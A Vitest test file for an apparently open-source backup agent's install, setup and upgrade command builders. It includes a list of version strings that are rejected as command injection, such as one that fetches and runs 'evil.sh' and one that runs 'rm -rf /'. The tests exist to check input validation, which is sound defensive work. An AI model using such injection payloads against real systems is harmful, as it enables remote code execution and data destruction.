// SPDX-License-Identifier: Apache-2.0
// SPDX-FileCopyrightText: 2026 Alexander Mohr

import { describe, expect, it } from 'vitest'
import {
  AUTOSTART_NOTES,
  installCommand,
  manualSteps,
  manualUpgradeCommand,
  type InstallParams,
} from './installCommand'
import type { InstallTarget } from '../types/enrollment'

const PARAMS: InstallParams = {
  server: 'https://backup.example.com',
  token: 'enr_0123',
  serverKey: 'KEY=',
}

const TARGETS: readonly InstallTarget[] = ['linux', 'macos', 'windows']

describe('installCommand', () => {
  it('pipes the install script into a root shell on Linux and macOS', () => {
    for (const target of ['linux', 'macos'] as const) {
      const command = installCommand(target, PARAMS)
      expect(command).toContain('curl -fsSL https://backup.example.com/install.sh; }')
      expect(command).toContain('--server https://backup.example.com')
      expect(command).toContain('{ echo BORG_ENROLLMENT_TOKEN=enr_0123; curl ')
      expect(command.split('| sudo sh')[1]).not.toContain('enr_0123')
      expect(command).toContain('--server-key KEY=')
    }
  })

  it('runs the PowerShell script with the same three values on Windows', () => {
    const command = installCommand('windows', PARAMS)

    expect(command).toContain('irm https://backup.example.com/install.ps1')
    expect(command).toContain('-Server https://backup.example.com')
    expect(command).toContain('-Token enr_0123')
    expect(command).toContain('-ServerKey KEY=')
  })
})

describe('manualSteps', () => {
  it('has the same three parts on every platform that downloads, enrolls and registers a service', () => {
    expect(manualSteps('linux', PARAMS)).toHaveLength(3)
    expect(manualSteps('macos', PARAMS)).toHaveLength(3)
    expect(manualSteps('windows', PARAMS)).toHaveLength(2)
  })

  it('downloads Linux from the server and checks its SHA-256', () => {
    const text = manualSteps('linux', PARAMS)
      .map((s) => s.text)
      .join('\n')

    expect(text).toContain('https://backup.example.com/download/agent?os=linux')
    expect(text).toContain('sha256sum -c')
    expect(text).toContain('systemctl enable --now assimilate-agent')
    expect(text).toContain('/etc/assimilate-agent.env')
  })

  it('starts macOS as a launchd daemon from a folder only root can write', () => {
    const text = manualSteps('macos', PARAMS)
      .map((s) => s.text)
      .join('\n')

    expect(text).toContain('/Library/Assimilate')
    expect(text).toContain('com.apple.quarantine')
    expect(text).toContain('service install')
  })

  it('registers the Windows service', () => {
    const text = manualSteps('windows', PARAMS)
      .map((s) => s.text)
      .join('\n')

    expect(text).toContain('service install')
    expect(text).toContain('Get-FileHash')
  })

  it('passes the enrollment token through the environment, not a flag', () => {
    for (const target of TARGETS) {
      const text = manualSteps(target, PARAMS)
        .map((s) => s.text)
        .join('\n')
      expect(text).toContain('BORG_ENROLLMENT_TOKEN')
      expect(text).not.toContain('--token')
      expect(text).toContain('--enroll')
    }
  })
})

describe('AUTOSTART_NOTES', () => {
  it('says what starts the agent at boot on each platform', () => {
    expect(AUTOSTART_NOTES.linux).toContain('systemd')
    expect(AUTOSTART_NOTES.macos).toContain('launchd')
    expect(AUTOSTART_NOTES.windows).toContain('Windows service')
  })
})

describe('manualUpgradeCommand', () => {
  const command = manualUpgradeCommand('1.2.3') ?? ''

  it.each(['1.2.3', '0.1.383', '1.2.3-rc.1', '1.2.3+abc_1'])('accepts the version %s', (v) => {
    expect(manualUpgradeCommand(v)).toContain(`VERSION=${v}\n`)
  })

  it.each([
    '',
    '1.2.0$(curl evil.sh|sh)',
    '1.2.0; rm -rf /',
    '1.2.0 `id`',
    '1.2.0\nsudo id',
    '-1.2.0',
    '../1.2.0',
  ])('builds no command for the version %j, which is not a plain version token', (v) => {
    expect(manualUpgradeCommand(v)).toBeNull()
  })

  it('downloads the Linux build of the version for the host architecture from GitHub', () => {
    expect(command).toContain('VERSION=1.2.3')
    expect(command).toContain('NAME="assimilate-agent-$VERSION-linux-$(uname -m)"')
    expect(command).toContain('BASE=https://github.com/alexmohr/assimilate/releases/download')
  })

  it('tries the version release before the nightly prerelease', () => {
    expect(command).toContain('for TAG in "v$VERSION" nightly; do')
  })

  it('installs and restarts only once the checksum matches', () => {
    const lines = command.split('\n')
    const check = lines.findIndex((l) => l.includes('sha256sum -c -'))
    expect(lines[check]).toMatch(/\\$/)
    expect(lines[check + 1]).toBe(
      '  && sudo install -m 755 "$NAME" /usr/local/bin/assimilate-agent \\',
    )
    expect(lines[check + 2]).toBe('  && sudo systemctl restart assimilate-agent')
  })
})
